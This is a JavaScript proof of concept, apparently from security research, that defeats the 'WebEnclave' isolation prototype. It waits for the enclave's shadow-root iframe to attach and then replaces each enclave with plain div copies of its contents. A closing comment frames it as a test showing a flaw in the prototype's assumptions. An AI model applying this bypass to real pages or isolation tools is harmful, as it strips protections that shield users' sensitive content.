var div_array = []
var enclaves = document.getElementsByTagName("web-enclave"); // Grab the enclaves

function sleep(ms) {
    return new Promise(resolve => setTimeout(resolve, ms));
}

async function main(){  
    for (var i=0; i<enclaves.length; i++) {  // Copy the enclaves HTML
        var divdiv = document.createElement("div");
        divdiv.innerHTML = enclaves[i].innerHTML;
        div_array.push(divdiv);
    }
    
    await sleep(10);  // Give WebEnclave some time to start processing
    
    for(var i=0; i<div_array.length; i++){
        // Once WebEnclave is running, wait for WebEnclave to reattach the enclave outer iframe
        while(chrome.dom.openOrClosedShadowRoot(enclaves[0]) == null || chrome.dom.openOrClosedShadowRoot(enclaves[0]).children.length == 0){
            // Debug messages
            //var temp = chrome.dom.openOrClosedShadowRoot(enclaves[0]);
            //console.log(temp);
            //console.log(temp.children.length)
            await sleep(5);
        }
        enclaves[0].replaceWith(div_array[i]); // Once attached, replace it with divs built earllier
        //console.log(i + " finished")
    }
}

main();


/*
* While the Delay conditon of prior tests worked fine by itself, it is unclear whether such an attack could truly go
*   unnoticed as any attempt by WebEnclae to reattach the iframes would fail. As such, this iteration waits until 
*   after the iframes are a ttached to demonstrate this is a fundemental issue in assumptions rather than a simple 
*   oversight in the research prototype
**/

